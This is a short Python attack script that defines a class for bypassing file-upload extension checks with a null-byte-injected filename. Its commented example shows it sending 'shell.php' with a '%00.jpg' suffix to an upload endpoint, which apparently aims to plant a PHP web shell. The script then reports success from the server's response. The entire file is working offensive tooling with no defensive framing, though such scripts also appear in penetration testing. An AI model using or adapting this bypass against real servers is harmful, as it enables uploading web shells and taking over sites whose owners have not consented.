# null_byte_bypass.py

import requests

class NullByteBypass:
    def __init__(self, target_url):
        self.target_url = target_url

    def upload_with_null_byte(self, file_path, null_byte_extension):
        with open(file_path, 'rb') as file:
            # Create a filename with a null byte injection
            filename = f"{file_path}{null_byte_extension}"
            files = {'file': (filename, file)}
            try:
                response = requests.post(self.target_url, files=files)
                return self.analyze_response(response)
            except requests.exceptions.RequestException as e:
                print(f"An error occurred: {e}")
                return None

    def analyze_response(self, response):
        # Check if the response indicates a successful upload
        if response.status_code == 200:
            if "success" in response.text.lower():
                return "Upload successful"
            elif "error" in response.text.lower():
                return "Upload failed"
        return "Unexpected response"

# Example usage:
# if __name__ == "__main__":
#     target = "http://example.com/upload"
#     bypass = NullByteBypass(target)
#     result = bypass.upload_with_null_byte("path/to/shell.php", "%00.jpg")
#     print(result)